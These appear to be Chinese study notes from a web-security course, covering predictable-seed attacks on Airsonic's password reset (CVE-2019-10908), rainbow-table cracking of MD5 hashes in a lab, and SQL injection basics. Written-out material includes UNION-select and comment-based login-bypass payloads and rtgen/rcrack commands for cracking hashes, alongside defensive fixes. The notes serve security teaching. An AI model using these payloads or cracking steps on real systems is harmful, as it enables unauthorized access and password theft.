> 原文 p107 的底层原理：**"计算机是一种执行确定行为的机器，因此是无法生成真正的随机数的。虽然伪随机数生成器从算法设计层面满足了相似的随机性特征，但其一旦设定了种子值，其生成的随机数序列就是完全确定的。正因如此，我们要尽量确保种子值对于攻击者是不可预测的。"**

###### 风险 3：非密码学安全的随机数生成器（p108）

```java
String generateUrl( String baseUrl ) {
   Random randomGen = new Random();
   randomGen.setSeed((new Date()).getTime());
   return (baseUrl + randomGen.nextInt(400000000) + ".html");
}
```

**分析**：
- 种子值由 `(new Date()).getTime()` 生成，该数值为 **1970 年 1 月 1 日 00:00:00 GMT 至今的毫秒数**，已经具备较强的随机性和不可预测性；
- **但 `Random.nextInt()` 是 `java.util.Random` 类的成员函数，而 `java.util.Random` 是一个统计学意义上的伪随机数生成器**，因此会更容易被攻击者猜测到生成的数值；
- **对于安全性敏感的应用，建议使用密码学安全的随机数生成器 `java.security.SecureRandom`。**

> [!note] 三层递进的记忆方式
> 种子**固定** → 种子**空间小** → 种子**不可预测但生成器是 PRNG**。
> 三个案例逐级"修复"却逐级仍有洞，说明**"种子随机"与"生成器安全"是两个独立必要条件**。

#### 案例实战：CVE-2019-10908（p108-p117）

> [!tip] 本讲引用"Talk is cheap, show me the code"——要**知其然更要知其所以然**，实战攻击伪随机数生成器。

| 属性 | 值 |
|---|---|
| CVE | `CVE-2019-10908` |
| 软件 | **Airsonic 10.2.1** |
| 性质 | 免费开源的、由社区驱动开发和维护的 Web 应用，提供**分享和访问多媒体流**功能 |
| 漏洞点 | `RecoverController.java` 通过 `org.apache.commons.lang.RandomStringUtils` 生成用户密码 |

**两个潜在安全隐患（原文明确列举）**：
1. `RandomStringUtils` 内部实现其实使用了 **`java.util.Random`**，而 `Random` 类是 **PRNG**，无法提供密码学安全的伪随机数生成；
2. `RandomStringUtils` 使用了 **48bit 的种子**，使其能够较容易地被攻击者爆破。

###### 源码追踪（p109-p111）

**`RecoverController.java` 关键行**：

```java
package org.airsonic.player.controller;
// ...
import org.apache.commons.lang.RandomStringUtils;
// ...
public ModelAndView recover(HttpServletRequest request, HttpServletResponse res
   Map<String, Object> map = new HashMap<String, Object>();
   String usernameOrEmail = StringUtils.trimToNull(request.getParameter("usern
   if (usernameOrEmail != null) {
       map.put("usernameOrEmail", usernameOrEmail);
       User user = getUserByUsernameOrEmail(usernameOrEmail);
       boolean captchaOk;
       if (settingsService.isCaptchaEnabled()) {
           String recaptchaResponse = request.getParameter("g-recaptcha-respon
           ReCaptcha captcha = new ReCaptcha(settingsService.getRecaptchaSecre
           captchaOk = recaptchaResponse != null && captcha.isValid(recaptchaR
       } else {
           captchaOk = true;
       }
       if (!captchaOk) {
           map.put("error", "recover.error.invalidcaptcha");
       } else if (user == null) {
           map.put("error", "recover.error.usernotfound");
       } else if (user.getEmail() == null) {
           map.put("error", "recover.error.noemail");
       } else {
           // 注释
           // 这行代码引入了潜在的安全风险
           String password = RandomStringUtils.randomAlphanumeric(8);
// ...
```

**`RandomStringUtils` 关键点**：

```java
package org.apache.commons.lang;
import java.util.Random;
public class RandomStringUtils {
   // 注释1
   private static final Random RANDOM = new Random();
   public RandomStringUtils() {
   }
   // ...
   // 注释2
   public static String randomAlphanumeric(int count) {
       return random(count, true, true);
   }
   // ...
   // 老师加的注释3
   public static String random(int count, int start, int end, boolean letters,
   // ...
```

**三条注释的含义（原文 p110 解释）**：
- **注释 1**：`RandomStringUtils` 类在调用过程中会创建一个**静态成员变量 `RANDOM`**，在应用运行过程中**这个变量会一直存在**；
- **注释 2**：`randomAlphanumeric` 的函数实现，不断追踪函数调用栈可以发现最终调用了注释 3 部分的函数，**调用过程最后一个函数参数即是注释 1 创建的 `RANDOM` 变量**；
- **关键结论**：这一调用过程意味着 **`RANDOM` 是唯一一组随机数序列，只要我们判断出 `RANDOM` 序列即可执行攻击**。

**`java.util.Random` 的无参构造（种子来源）**：

```java
public Random() {
   this(seedUniquifier() ^ System.nanoTime());
}
private static long seedUniquifier() {
   // L'Ecuyer, "Tables of Linear Congruential Generators of
   // Different Sizes and Good Lattice Structure", 1999
   for (;;) {
       long current = seedUniquifier.get();
       long next = current * 1181783497276652981L;
       if (seedUniquifier.compareAndSet(current, next))
           return next;
   }
}
```

**调试观察（原文给出的实测值）**：

**Demo 程序**：

```java
import org.apache.commons.lang.RandomStringUtils;
public class Main {
   public static void main(String[] args) {
       System.out.println("Hello World!");
       String password = RandomStringUtils.randomAlphanumeric(8);
       System.out.println(password);
   }
}
```

- 通过 IDEA 调试模式、断点下在 `Random()` 内部、用 Expression 查看功能观察种子值；
- **多次执行 Demo 程序可发现 `seedUniquifier()` 的取值序列每次都是相同的**：

```text
8006678197202707420
-3282039941672302964
3620162808252824828
```

- 由于种子值 = `seedUniquifier() ^ System.nanoTime()`，而 `seedUniquifier()` 的序列固定，因此**种子值将取决于 `System.nanoTime()` 函数**。

###### 攻击可行性测算（p113-p117，本讲最精彩的部分）

**第一步：确认种子空间**

> `System.nanoTime()` 的取值空间为 **48bit**，取值范围为 $2^{48} = 281474976710656 \approx 2.8 \times 10^{14}$

**第二步：测量本机算力**

```java
import org.apache.commons.lang.RandomStringUtils;
public class Main {
   public static void main(String[] args) {
       // write your code here
       System.out.println("Hello World!");
       long startTime = System.nanoTime();
       for (int i = 0; i < 100000000; i++) {
           String password = RandomStringUtils.randomAlphanumeric(8);
       }
       long duringTime = System.nanoTime() - startTime;
       System.out.println(duringTime);
       System.out.println(duringTime / 1000000000.0);
   }
}
```

```text
Hello World!
13950490348
13.950490348
Process finished with exit code 0
```

→ **进行 $10^8$ 次运算需要 13.95 秒**

**第三步：串行爆破时间估算**

$$\frac{2.8 \times 10^{14}}{10^8} \times 13.95 = 3.9 \times 10^7 \text{ 秒} = 10833 \text{ 小时} = 451 \text{ 天}$$

**第四步：并行优化（从单核到多核）**

作者观察到 Demo 程序是**单进程单线程**应用，而自己的电脑是 **8 核 16 线程**；运行期间**仅有一个核心达到 100% 占用**。于是优化执行逻辑，**预期可取得 16 倍性能提升**：

```java
package org.example;
import org.apache.commons.lang.RandomStringUtils;
import java.util.Random;
import java.util.stream.IntStream;
import java.time.Instant;
import java.time.Duration;
import java.security.SecureRandom;
public class Main {
   public static void main(String[] args) {
       if (args.length != 2) {
           System.out.println("must be 2 arguments");
           return;
       }
       int from = Integer.parseInt(args[0]);
       int to = Integer.parseInt(args[1]);
       System.out.println("from " + from + " to " + to);
       System.out.println(Runtime.getRuntime().availableProcessors());
       eval("sequential", () -> {
           for (int i = 0; i <= 100000000; i++) {
               new RandomStringUtilsTest(i).randomAlphanumeric(8);
           }
       });
       eval("parallel", () -> {
           IntStream.range(0, 100000000).parallel().forEach(i -> new RandomStr
       });
   }
   public static void eval(String task, Runnable runnable) {
       Instant start = Instant.now();
       runnable.run();
       Instant end = Instant.now();
       System.out.printf("%s spend %s%n", task, Duration.between(start, end));
   }
}
```

**实测结果**：

```text
from 1 to 100000
16
sequential spend PT15.235S
parallel spend PT1.826S
Process finished with exit code 0
```

→ **并行计算下的效率大约是串行计算的 16 倍**（且执行期间 CPU 全核心运行）

**第五步：云端扩展**

> 原文：**"在实际应用场景中，我们完全可以通过调度云端计算机使上百核心的并发计算，我们以 128 核心为例"**

$$\frac{451 \text{ 天}}{128} \approx 3.5 \text{ 天}$$

> [!note] 关键结论（原文 p117）
> 1. **只需要 3.5 天即可完成针对该漏洞的攻击**；
> 2. 实际情况往往更复杂——比如已知的随机数已经是生成的第几百个随机数，由于需要产生较长的随机数序列进行匹配，会导致更大的计算量；
> 3. **但是这种计算量增长都是线性的**，我们仍然可以根据需求选择能够负载的时间和金钱成本，顺利完成攻击。

> [!info] 建议复习原书图表：第 114 页 - 单核运行期间 CPU 占用率截图 / 第 116 页 - 全核心运行截图
> 一句话概括：两图对比"仅 1 个核心 100% 占用"与"全部核心满载"；
> 核心结论是**PRNG 爆破是典型的"可 embarrassingly parallel"任务**——种子空间可任意切分，因此"种子位数"才是唯一真正的安全边界，单机性能只是成本问题。

#### 安全实践（p117-p118）

**开源项目的修复方案（两个层面）**：

1. **包的使用层面**：取消 `org.apache.commons.lang.RandomStringUtils` 的使用，替换为 **`java.security.SecureRandom`**——该随机数生成器**从算法设计角度上是密码学安全的**，同时内部所使用的**种子值强度也会更高**；
2. **代码实现层面**：放弃原有的 `RandomStringUtils.randomAlphanumeric` 函数，转为使用新的代码实现：

```java
   private static final String SYMBOLS = "abcdefghi jklmnopqrstuvwxyzABCDEFGHI
   private final SecureRandom random = new SecureRandom();
   private static final int PASSWORD_LENGTH = 32;
   // ...
   StringBuilder sb = new StringBuilder(PASSWORD_LENGTH);
   for(int i=0; i<PASSWORD_LENGTH; i++) {
       int index = random.nextInt(SYMBOLS.length());
       sb.append(SYMBOLS.charAt(index));
   }
   String password = sb.toString();
```

> [!warning] 原文笔误
> 上述常量 `SYMBOLS` 的值为 `"abcdefghi jklmnopqrstuvwxyzABCDEFGHI...`——**`i` 与 `j` 之间出现了一个空格**，疑为原文排版错误。该空格会导致空格字符被纳入密码字符集。如实标注。
> 另外注意修复后 `PASSWORD_LENGTH = 32`（原为 8），**长度与随机源同时加强**。

**各语言/平台的 CPRNG 对照表（p118，高频实用考点）**：

| 环境 | 推荐随机源 |
|---|---|
| **Linux / MacOS** | 大部分加密库内部依赖于 **`/dev/random`** 或 **`/dev/urandom`** 这两个随机源 |
| **Windows** | 可以使用 **Crypto API** 或者 **BCryptGenRandom** |
| **C#** | `System.Security.Cryptography.RandomNumberGenerator` |
| **Python** | `os.urandom` 或 `secrets` 库 |
| **Java** | `java.security.SecureRandom` |

#### 总结与思考题（p118-p119）

**知识脉络**：常规 PRNG **基于概率设计**；为保证安全则需使用 **CPRNG**。PRNG/CPRNG 生成的数字可以理解为**重复周期非常大的序列**，因此能够满足随机性需求；**既然是序列就一定有一个开始，这个开始值由种子值（seed）确定**。

**在 PRNG 与 CPRNG 算法安全的情况下，种子值的安全成为关键要素**——一旦种子值可以被预测，则生成的所有随机数都将可以被预测。由此引发的安全风险包括：**无效的随机数、小空间种子值、非密码学安全的随机数生成器**。

> [!warning] 作者的现实观察（p119）
> "虽然围绕密码学和随机数展开的攻击案例并不多见……**这类攻击要求攻击者具备足够深厚的密码学和随机数相关的知识，同时需要具备一定的开发功底。正因如此，许多开发者并未重视这类安全问题**，与 CVE-2019-10908 相似的安全风险**仍普遍存在于许多应用中**。"

> [!question] 思考题（原文）
> 本节课我们以 CVE-2019-10908 为例研究了随机数攻击中的**种子爆破攻击**，你可以尝试从 **PRNG v.s. CPRNG** 的角度分析其安全缺陷吗？

---

### 11 忘记加"盐"：加密结果强度不够吗？（p121）

> [!tip] 本讲定位
> 用**烹饪加盐**做隐喻：加盐一方面**去除字符串本身的特征**，另一方面**增强字符串的复杂度**。
> 一句话结论：**经过加盐处理的散列结果与未加盐处理的散列结果，极大概率是不相同的，这一过程大大提高了散列算法的安全性。**
> 本讲是第二篇的收官，也是**唯一一讲动手做了一个完整攻击链（彩虹表）**的密码学课。

#### HASH 函数（p122）

| 概念 | 定义 |
|---|---|
| **HASH 函数** | 又称**散列函数**，是为一段数据创建**数字指纹**的方法 |
| **散列值** | 创建生成的数字指纹；由于经过了压缩，它的长度较原始输入短了很多，因此也称为**摘要** |
| **不可逆特性** | 指**攻击者无法从散列值进行逆向推导，进而获得原始输入** |

**Web 业务中的典型用法**：得益于不可逆特性，通常使用散列值作为**用户密码**存储进数据库。这样 Web 业务系统**既可以校验用户密码的正确性，又无法真正得知用户密码明文**。

#### HASH 的应用（p122-p125）

**HASH 的优秀特性**：计算不可逆、难以伪造、数据压缩。

| 应用 | 原理 |
|---|---|
| **数据完整性校验** | 基于**计算不可逆**和**难以伪造**两个特性。将要传递的数据作为 HASH 函数的输入生成散列值 A；**在接收端对收到的数据重新计算**得到散列值 B；通过对比 A 和 B，快速判断数据传输的**完整性**和数据的**真实性** |
| **官方发布物校验** | 许多官方发布的应用、开发组件和二进制可执行程序，都会在下载链接旁边附上对应的**散列值**，方便终端用户在下载完成后对比。**即使遭遇了 DNS 污染、中间人攻击，或者官方遭遇入侵导致安装包被替换**，也可以清晰地判断出恶意应用 |
| **散列表** | 基于**数据压缩**特性。通常被用来**根据关键字快速查找数据记录**。形象例子是字典——关键词是英文单词，完整记录包含拼写、音标、解释、例句——可以理解为一种**从完整数据记录到单词的映射关系** |
| **错误校正（冗余校验）** | 数据传输、存储过程中由于**信号干扰、物理介质不稳定性**等原因经常出现数据错误；通过计算散列值判断数据完整性，这种方案称为**冗余校验**。更进一步，甚至可以通过定义不同的 HASH 函数，使冗余校验**具备纠错能力** |

**Mac OS 实操**：Terminal 里已集成 `md5` 命令，可通过 `md5` 命令快速计算出一个文件的 md5 散列值，与官网展示的散列值对比即可。

> [!warning] 原文表述不严谨（显式标注）
> 第 122 页原文写作："将要传递的数据作为 HASH 函数的输入，生成散列值 A；**再在接收端将 A 作为 HASH 函数的输入，生成散列值 B**。通过对比 A 和 B……"
> 按标准做法，接收端应是**对接收到的数据重新计算**散列值 B，而不是"把 A 再哈希一次"（那样 A 与 B 恒不相等，逻辑不成立）。**原文此处表述有误**，按标准做法理解。

#### 盐与密码存储（p125-p126）

**盐的主要应用场景之一**：用户账户认证过程（密码存储）。

| 存储方案 | 后果 |
|---|---|
| **明文** | 一旦发生入侵事件，或系统存在漏洞使得数据库外泄，就会导致**大规模的用户账户外泄**，这种安全事件是**灾难性的** |
| **散列值** | 目前大部分系统采取的方案。即使是系统也无法得知用户的密码是什么 |

**散列值方案的认证流程**：系统通过用户输入获得密码 → 让密码经过 HASH 函数处理产生散列值 → 与数据库中存储的散列值对比，相同则认证成功。

**攻击者的困境**：即使黑客通过漏洞获得了数据库内的全部数据，他获得的**仅仅是密码经过 HASH 函数运算得出的散列值**，而这个散列值并不能够帮助他登录系统。**为了达到登录的目的，黑客必须找到一段数据，这段数据的 HASH 运算结果需要与黑客获得的散列值一致。**

**三种可选攻击方案**：**暴力破解、字典攻击、彩虹表攻击**。

#### 暴力破解与字典攻击的量化分析（p126-p127）

**取值空间计算**：

```text
单字符取值范围 ≈ 26 + 26 + 10 + 10 = 72
8个字符的密码取值空间 = 72 ^ 8 = 722204136308736 ≈ 72万亿
```

> 假设：一般用户密码的单字符可选范围是 **26 个小写字母 + 26 个大写字母 + 10 个数字 + 少数特殊字符**（≈72 种）；**8 位密码并不算强度很高的设置**。

**暴力破解的时间成本**（按每秒能计算 100 万个密码的散列值）：

$$\frac{722204136308736}{1000000 \times 3600 \times 24} \approx 8358 \text{ 天} \approx 22.9 \text{ 年}$$

**字典攻击的空间成本**（按每个 8 位密码占据 8 个字节）：

$$\frac{722204136308736 \times 8.0}{1024^4} \approx 5254 \text{ TB}$$

> [!note] 关键结论（原文 p127）
> **暴力破解没有空间占用但时间消耗过大；字典攻击几乎没有时间占用但空间消耗过大。**
> 因此为了有效地对散列值进行攻击，需要一种**更可行的方案**：**能接受多一些的解密时间，但希望它不要占用过大的空间**。
> **这种平衡了时间和空间的攻击方案就是彩虹表攻击。**

#### 彩虹表攻击（p127-p131）

###### HASH 链（预计算）

**原理**：**以字典攻击为基础，通过算法设计来实现"时间换取空间"的效果**。彩虹表攻击中所涉及的算法就是**预计算的 HASH 链**。

**归约函数 R（约简函数）**：
- 原文提醒"**千万不要为这个名字感到困惑，它其实并没有真实地表达什么含义**"，可简单理解为一个新函数 R；
- **R 函数与 HASH 函数执行相反的运算流程**：HASH 函数将原始输入映射到 HASH 散列值，而 **R 函数则是将 HASH 散列值映射回原始输入，并且 R 函数的映射关系是可以任意指定的**。

**构建一个 HASH 链（原文示例，以 MD5 为例）**：

| 轮 | 运算 | 结果 |
|---|---|---|
| 起点 | 随机选择一段明文 | `talentsec` |
| 1 | 对其取 md5 散列 | `6f66114d09e7b9ddbfa8b286ea1e57a7` |
| 2 | 按自己喜好定义 R 函数，用 R 对散列值运算 | `aaaaaaaaa` |
| 3 | 重复 HASH / R 过程 | …… |
| 终点 | （2 轮计算后的链尾） | `bbbbbbbbb` |

**存储形态**：**只需要保存 HASH 链的头和尾**——上述示例只进行了 2 轮计算，所以存储形态是 **`(talentsec, bbbbbbbbb)`**。

**如何使用 HASH 链攻击**：对目标散列值进行**多轮次的 R 函数、HASH 函数计算**，可以取得多个原始输入；**如果原始输入与 HASH 链的头或者尾产生碰撞，HASH 散列值的破解结果则很有可能存在于该链条中**——通过**从头执行 HASH 链的计算过程**得出破解结果。

**两个场景示例（原文）**：

| 待破解散列值 | 计算路径 | 匹配 | 破解结果 |
|---|---|---|---|
| `552e6a97297c53e592208cf97fbb3b6` | 1 次 R 函数 | 得到 `bbbbbbbbb`，匹配到链 `(talentsec,bbbbbbbbb)` | `aaaaaaaaa` |
| `6f66114d09e7b9ddbfa8b286ea1e57a7` | R → HASH → R | 得到 `bbbbbbbbb`，匹配到链 `(talentsec,bbbbbbbbb)` | `talentsec` |

> [!note] 重要限制（原文 p129）
> **破解中需要的运算轮次，一般与 HASH 链的计算轮次相同**；如果达到了计算轮次却并未找到匹配的 HASH 链，则直接返回**破解失败**。

**理想性能测算（仍是 8 位密码场景）**：

```text
722204136308736 / 50000000 ≈ 14444082 条HASH链
722204136308736 * 16 / (50000000 * 1024 * 1024) ≈ 220 MB
```

```text
100000000 / (1000000 * 60) ≈ 1.67 mins
```

→ **假设定义每条 HASH 链能执行 1 亿次计算，完成 HASH 链集的存储只需要大约 220MB 的空间**；按每秒 100 万次的速度，**单一 HASH 散列值从生成一条新链到完成匹配的时间预计不超过 2 分钟**。

###### 为什么还需要彩虹表（预计算 HASH 链集的不足）

**核心问题：R 函数引起的链碰撞**。
- 每条 HASH 链能够覆盖的攻击范围，与它执行的**计算次数呈现线性相关**；
- 最理想情况是每条链覆盖的范围**彼此互斥**，这样 $n$ 条链覆盖的范围就是 $n \times$ 单链计算次数 / 2；
- **但现实往往没有这么理想——R 函数的选择与设计可能会导致碰撞情况的发生**；
- **一旦中间某节点发生碰撞，就会导致后续节点全部碰撞**，这样会大大缩小预计算 HASH 链集能够覆盖的攻击范围；
- 又因为**预计算 HASH 链只保存首尾节点**，因此**想要发现两条链的高度相似性是非常难的**。

**彩虹表的设计理念**：**在生成预计算的 HASH 链时采用多种 R 函数**，即**在每个轮次的计算中分别使用 R1、R2、R3 函数等**。

| 对比 | 预计算 HASH 链集 | 彩虹表 |
|---|---|---|
| R 函数 | **单一 R 函数** | **每轮使用不同 R 函数（R1、R2、R3…）** |
| 碰撞后果 | 中间某节点碰撞 → **后续节点全部碰撞** | 即使部分节点碰撞，**由于发生碰撞的位置并非在同一序列、使用的 R 函数也不是同一个，因此后续产生的节点也不相同** |
| 相似链检测 | 难以发现 | 即使同一序列位置碰撞导致后续节点完全相同，**因为末节点相同，仍可以非常快速地找出这条相似链并删除**以优化存储空间 |
| 破解时序列结果 | **唯一**（只用同一个 R 函数） | **多个**——需要将待破解的 HASH 散列**带入不同位置**，从而得出多个序列结果 |

> [!note] 一句话定义
> **彩虹表 = 经过精密设计的预计算 HASH 链集**，在攻击时能发挥出理想的性能表现。
> 原文明确：**"预计算的 HASH 链集就是彩虹表吗？其实并非如此。"**

#### 案例实战：彩虹表破解 MD5（p132-p134）

**靶场**：打开 MiTuan 并选择【极客时间 - 漏洞挖掘与智能攻防实战】靶场，进入后选择【**忘记加"盐"：加密结果强度不够吗？**】靶机环境。这是一个很简单的登录界面。

**第一步：用注入拿到密码散列值**

```sql
User = ' union select username,password from users; 
Password = 1
```

**取回的用户名与密码散列值**：

```text
Dumb
2b161cb042f799e5f43ae6efc9e57926
```

（原文提示："如果你不理解这个注入过程，不要担心，下一节课我们就会深入探讨 SQL 注入漏洞。"）

**第二步：运行彩虹表工具**

```bash
docker build -t rainbow:v0 . # 构建镜像
docker run -it rainbow:v0 # 启动容器并获得交互式shell
# 生成 md5哈希函数的 1-9a-zA-Z 最短1位 最长5位 10种不同R函数组合 每条链5000长度 10000条链
./rtgen md5 mixalpha-numeric 1 5 10 10000 60000 0
# 生成彩虹表之后排序，方便结果查找
./rtsort .
# 执行彩虹表破解，极小概率失败，主要是由于彩虹表具有不确定性，因此不能确保成功
./rcrack . -h 2b161cb042f799e5f43ae6efc9e57926
```

> [!warning] 原文注释与命令参数不一致（显式标注）
> 注释写"每条链 **5000** 长度 **10000** 条链"，而 `rtgen` 参数为 `10000 60000`——按 rtgen 的参数顺序（`chain_len chain_count`）应为**每条链 10000 长度、60000 条链**。
> **原文注释与命令参数不一致，如实标注，不做推测修正。**

**第三步：破解结果（不到 1 秒）**

```text
1 rainbow tables found
memory available: 1033964748 bytes
memory for rainbow chain traverse: 160000 bytes per hash, 160000 bytes for 1 ha
memory for rainbow table buffer: 2 x 960016 bytes
disk: ./md5_mixalpha-numeric#1-5_10_10000x60000_0.rt: 960000 bytes read
disk: finished reading all files
plaintext of 2b161cb042f799e5f43ae6efc9e57926 is t1sec
statistics
----------------------------------------------------------------
plaintext found:                             1 of 1
total time:                                  0.90 s
time of chain traverse:                      0.90 s
time of alarm check:                         0.00 s
time of disk read:                           0.00 s
hash & reduce calculation of chain traverse: 49990000
hash & reduce calculation of alarm check:    49990
number of alarm:                             257
performance of chain traverse:               55.54 million/s
performance of alarm check:                  16.66 million/s
result
----------------------------------------------------------------
2b161cb042f799e5f43ae6efc9e57926  t1sec  hex:7431736563
```

| 指标 | 实测值 |
|---|---|
| 密码明文 | **`t1sec`** |
| 总耗时 | **0.90 s** |
| 链遍历性能 | **55.54 million/s**（每秒约 5500 万条链） |
| 告警检查性能 | 16.66 million/s |
| 告警次数 | 257 |

**工具地址**：`https://github.com/talentsec/rainbow`

#### 安全实践：密码该怎么存（p134-p135）

| 方案 | 安全性 | 说明 |
|---|---|---|
| **① 存储明文 `secret`** | **最低** | 一旦系统遭遇攻击，会导致**所有账户密码泄露**，因此**毫无安全性可言**，在实际应用中已经被抛弃 |
| **② 存储 `HASH(secret)`** | 中 | 系统即使受到入侵，攻击者获得的也只是 HASH 散列值。**但是由于彩虹表的存在，密码依然很容易被破解** |
| **③ 存储 `HASH(secret + salt)`** | **可接受** | **在保证每个用户的 salt 不一样的情况下**，这种方案的安全性是可接受的。为保证这一点，**可以选择用户名、手机号等信息作为 salt** |

**加盐的效果演示（原文示例）**：

```text
talentsec
```

```text
MD5 ("talentsec") = 0fd2671a7c179391e3e3ebb6ec70fa8f
```

```text
MD5 ("talentsecwwwhhhttt") = 91a9740ca090824cb00c4be0a319fb89
```

**加盐的安全收益（原文论证链）**：
1. 原密码 `talentsec` **长度仅有 9 位，且完全使用小写英文字母**，取值空间很小，**很容易被彩虹表攻击**；
2. 在用户的密码后添加特定字符串（如新增用户的**用户名**）→ **加盐之后密码位数变长了，同时散列结果也发生了变化**；
3. **考虑到数据长度大幅增加，攻击者直接使用彩虹表攻击难度非常高**；
4. 如果想要成功攻击散列值，攻击者**需要了解加盐的逻辑，并且以此逻辑重新生成彩虹表**；
5. **即便如此，因为每个用户的加盐都是不一样的，攻击复杂度也只能针对单一密码降低，攻击者仍然无法使用彩虹表实现批量攻击** → **大大提高密码存储的安全性**。

> [!warning] 关键结论：加盐防的是"批量"，不是"单个"
> 加盐并不能阻止攻击者针对某一个特定哈希做破解——它把攻击成本从"**一次建表，全网通用**"变成"**一个用户一张表**"。
> 这也是为什么现代实践还要求用**慢哈希**（bcrypt/scrypt/Argon2）而不是单纯"MD5+盐"。原文此处未展开慢哈希，**笔记补充但不混入原文结论**。

#### 总结与思考题（p135-p136）

**知识脉络**：
- **HASH 函数**具备**计算不可逆、数据长度压缩、难以伪造**等特性 → 应用场景包括数据传递完整性校验、数据压缩与摘要、数据纠错与散列表等；
- 过去普遍采用 `HASH(secret)` 存储用户密码，面临的攻击主要是**暴力破解、字典攻击**，这两种攻击方式因为**在时间和空间上的损耗过高**，难以真正实施；
- **彩虹表的出现打破了平静**——通过特殊设计的算法实现了**时空平衡**，让攻击 HASH 散列值成为可能。

> [!question] 思考题（原文）
> 在使用 HASH 链进行 HASH 散列值破解的过程中，如果原始输入与 HASH 链的头或者尾产生碰撞，**为什么是"很大可能性"而不是"一定"在该链条中存在 HASH 散列值的破解结果呢？**

> [!note] 留言精华：思考题的答案（读者 DoHer4S 与 E-N，作者未置可否但被选为精选，p137-p138）
> **E-N 的回答（更精确）**：**"其实是由于 R 函数的输出空间是固定的，输入不同的 hash 值也可能得到相同的计算结果。"**
> 假设待破解的值是 $h_0$，**如果存在 $h_1$ 使 $R(h_1) = R(h_0)$，那我们碰撞的链条可能是含 $h_1$ 的链条而不是 $h_0$ 的链条**，而 hash 值不同对应的明文肯定是不同的，因此无法实现破解。
> **DoHer4S 的补充**：因 HASH 计算不可逆，只能通过构建广泛的 HASH 链进行爆破（其实也是碰撞）；能否碰撞出原始密码的关键取决于 **HASH 链中由 R 函数产生的链值**——**只有 R 函数生成的值才拥有原值**，这种概率非常小，需要构建非常长的 HASH 链才可能碰撞出中间拥有原始输入值的 HASH 链。

---

## 第三篇 注入攻防与自动化工具（讲 12-20，p139-p257）

> [!abstract] 本篇主线
> 这一篇对应 **OWASP Top 10 2021 排名第三**的风险类别：**A03 Injection（注入）**。作者特别强调：注入**在上一份 OWASP Top 10 榜单中排名第一**，是过去十年最具威慑力的漏洞类型之一。
>
> 作者给注入下的抽象定义极其凝练，务必背下来：
> **"注入攻击的本质是数据段与指令段的混淆——攻击者在原本应该作为数据段的输入中插入了恶意指令，同时将该恶意指令作为代码执行。"**
> （比喻：《西游记》里孙悟空六次钻进妖怪肚子——**妖怪肚子原本是消化食物用的，却让孙悟空潜入其中大显神威**。）
>
> 九讲的组织方式：
> - 讲 12-13：**SQL注入** 的原理、起手式与六种技战法；
> - 讲 14-17：**sqlmap 四讲**——设计思路 / 设计架构 / 核心实现 / 核心功能（**这是全书对单一工具剖析最深入的部分**）；
> - 讲 18：**命令注入**——Web 应用为什么成了攻击者的 bash；
> - 讲 19-20：**失效的输入检测**（上 / 下）——6 种失效类型，以及其中最复杂的 **WAF 及 9 种绕过方式**。

---

### 12 注入（上）：SQL 注入起手式（p139）

> [!tip] 本讲定位
> 注入家族包括 **SQL 注入、命令注入、**XSS**、资源注入** 等多种类型，其中 **SQL 注入是最具代表性也是极为危险的一类**。
> 本讲建立两大能力：**发现注入点**（比利用更难）与**获取数据库结构信息**（为高级技法铺垫）。

#### 什么是注入（p140）

| 维度 | 内容 |
|---|---|
| **抽象定义** | **数据段与指令段的混淆**——攻击者在原本应该作为数据段的输入中插入恶意指令，同时将该恶意指令作为代码执行 |
| **SQL 注入成因** | 将**不可信的用户输入**与 **SQL 查询语句拼接**产生 |
| **危险程度** | 一方面**利用过程比较简单**；另一方面可能导致**数据库失窃、数据被篡改及清除**。更严重的情况下，可以通过应用程序传递恶意命令、**控制托管数据库的操作系统，并以此为跳点成功进入内网** |

#### SQL 注入的两类危害（p141-p143）

###### 危害 1：数据泄露（p141-p142）

**电商系统个人信息页面 URL**：

```text
https://example.com/user_info?username=talentsec
```

**正常 SQL**：

```sql
SELECT * FROM users WHERE username = 'talentsec';
```

**攻击者修改 `username` 参数为 `talentsec' or id = '1`**：

```sql
SELECT * FROM users WHERE username = 'talentsec' or id = '1';
```

**更复杂的场景（SQL 语句不止一个条件，增加了账户活跃条件）**：

```sql
SELECT * FROM users WHERE username = 'talentsec' and account_status = 'alive';
```

此时再套用原来的方式攻击**会破坏语句完整性**：

```sql
SELECT * FROM users WHERE username = 'talentsec' or id = '1' and account_status
```

**修复方法——增加 `--` 注释符**让 SQL 语句重新恢复为合法格式。`username` 参数被设置为 `talentsec' or id = '1' ; -- and account_status = 'alive`：

```sql
SELECT * FROM users WHERE username = 'talentsec' or id = '1' ; -- and account_s
```

> [!note] 关键结论
> **`--` 注释符的作用是"把开发者后来加的条件整段吃掉"**，这是让注入载荷重新变成合法 SQL 的通用手段。
> 原文：**"由于 SQL 注入漏洞的存在，攻击者可以通过调整参数内容，获取到本不应该访问到的数据，这就会造成业务系统关键数据的泄露。"**

###### 危害 2：修改程序执行逻辑（p142-p143）

**登录场景**：正常 SQL：

```sql
SELECT * FROM users WHERE username = 'talentsec' and password = 'TALENTSEC';
```

**攻击者构造**（用户名填 `talentsec';--`，密码填 `test`）：

```sql
SELECT * FROM users WHERE username = 'talentsec';--' and password = 'test';
```

**结果**：虽然真实密码并不是 `test`，但攻击者**成功登录了 `talentsec` 账户**——即**在仅知道用户名的情况下成功完成登录**。

#### SQL 注入实战技法：漏洞发现（p143）

> [!note] 核心判断（原文 p143）
> **"对于 SQL 注入漏洞来说，最难的一点其实是发现漏洞，而非利用漏洞。"**——因为利用过程相对简单，只要能发现漏洞，利用不是问题。

**何时需要重点关注（两点参考）**：

| # | 触发时机 |
|---|---|
| 1 | **通过表单提交认证的过程**——会将用户输入的凭据发送到应用程序后端，并与数据库中存储的凭据进行比对 |
| 2 | 一些**管理后台和 CMS 系统，通过用户传入的参数针对性查询数据**的时候 |

**参数覆盖面**：一名优秀的攻击者需要对应用系统的接口参数有**全面的了解**，这些参数包括 **POST 请求中隐藏的字段**，也包括 **HTTP Header 和 Cookie**。接下来需要对**每个参数**进行针对性的攻击尝试，并观测系统结果。

**检测字符/关键字清单**：

| 类别 | 载荷 | 用途 |
|---|---|---|
| 基础字符 | **`'`** 和 **`;`** | 分别用于**闭合字符串**以及**闭合 SQL 查询语句** |
| 注释符 | **`--`** 和 **`/\*\*/`** | 吃掉后续条件，恢复语句合法性 |
| SQL 关键字 | **`AND`** 和 **`OR`** | 判断参数是否能参与运算 |

**判定信号**：如果存在 SQL 注入漏洞，这两个字符（`'` 与 `;`）的输入**很有可能会触发系统报错**。

> [!warning] 易错点：不能只依赖报错
